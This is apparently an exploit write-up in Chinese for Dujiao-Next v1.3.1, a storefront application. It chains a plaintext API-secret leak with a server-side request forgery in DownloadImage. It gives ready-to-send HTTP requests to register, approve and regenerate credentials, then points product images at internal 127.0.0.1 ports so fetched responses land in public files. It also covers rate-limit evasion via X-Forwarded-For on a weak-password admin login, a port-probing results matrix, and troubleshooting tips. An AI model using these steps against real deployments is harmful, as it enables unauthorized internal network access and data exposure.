# Dujiao-Next v1.3.1 DownloadImage 任意内容落盘 + api_secret 明文出口（server-side request validation 落盘原语）

## 0. 前置条件
- 目标部署 Dujiao-Next v1.3.1（前台 faka 站 + admin 站分离，同域名子域）。
- 前台注册开放（registration_enabled=true），可自造普通用户。
- 已有超管 JWT（本次环境弱口令登录 admin 站 /api/v1/admin/login，可带 X-Forwarded-For 换桶）。
- site-connection：base_url=https://<faka 自身域名>（走 CF 时 Go http.Client 实测能过；用裸 IP 会落 nginx 默认 vhost 404，import 恒 500，必须用域名），api_key/api_secret 填已 approve 的用户凭证。

## 1. 用户注册（真用户身份可自造）
```
POST https://faka.<target>/api/v1/auth/register
Content-Type: application/json
{"email":"<新邮箱>","password":"<强口令>","agreement_accepted":true}
```
预期：200 + status_code:0 + data.token（用户 JWT）。

## 2. 申请上游 API 凭证（用户侧）
```
POST https://faka.<target>/api/v1/api-credential/apply
Authorization: Bearer <用户JWT>
```
预期：200 + status_code:0，data.id 为待审凭证 id。

## 3. 超管一键批准
```
POST https://admin.<target>/api/v1/admin/api-credentials/<id>/approve
Authorization: Bearer <超管JWT>
```
预期：200 + status_code:0，data.credential.status=approved。

## 4. 唯一明文 secret 出口（关键）
```
POST https://faka.<target>/api/v1/api-credential/regenerate
Authorization: Bearer <用户JWT>
```
预期：200 + status_code:0，data.api_secret 为 128hex 明文。任何普通注册用户即可拿到真实 HMAC-SHA256 签名密钥。

## 5. 用该 key/secret 自签 /api/v1/upstream/products/{id} 通过鉴权，触发 import
先建超管商品把 images 指向要探测的内网 URL：
```
POST https://admin.<target>/api/v1/admin/products
Authorization: Bearer <超管JWT>
Content-Type: application/json
{"images":["http://127.0.0.1/"],"is_active":true}
```
再触发下载：
```
POST https://admin.<target>/api/v1/admin/product-mappings/import
Authorization: Bearer <超管JWT>
Content-Type: application/json
{"connection_id":<自指向连接id>,"upstream_product_id":<上面建的id>}
```
预期：status_code:0 + data.local_product_id。

## 6. 三件套判据（判定下载是否真实发生）
1. `GET /api/v1/admin/products/<local_product_id>` → images 被替换为 `/uploads/upstream/<uuid>.jpg`；
2. `GET /api/v1/admin/media?scene=upstream` → total +1；
3. 匿名 `GET https://faka.<target>/uploads/upstream/<uuid>.jpg` → 200，字节与源一致（本环境 md5 与源完全相同，content-type 恒 image/jpeg，但落盘内容是响应体原样，如内网 HTML 也原样写入）。
三件套全成立 = DownloadImage 对该 URL 成功取回内容并落盘可读 = server-side request validation 阳性。
任一不成立（images 保留原 URL、media 零新增、import 仍 success——失败被吞）= 阴性，仅说明该口无 200 响应。

## 7. 本环境实测矩阵
- 阴性口：127.0.0.1:8888/、8888/login、8081/、7800/、9000/、3000/、3306/（3306 二进制协议非 200 直接失败，拿不到 MySQL 版本串）。
- 唯一阳性：127.0.0.1:80（nginx/aaPanel 默认 vhost 停站页），三件套全成立，回读 58286B，内容 aaPanel "Sorry, the website has been stopped" HTML，md5 54c6c965d6f4ffea80af522c502a8995。当前 80 口只承载停站页，无业务内容。

## 8. 第二取数通道
downloadContentImages：markdown/HTML content 里的图片引用同走 DownloadImage，可作另一条触发路径。

## 9. 失败常见原因
- base_url 用裸 IP（Host 不匹配落默认 vhost 404 → import 恒 500）；
- 凭证未 approve；
- 目标口返回非 200（失败被吞、import 仍报 success，别被 status_code=0 骗了，要看三件套）；
- 目标口是二进制协议（如 3306）。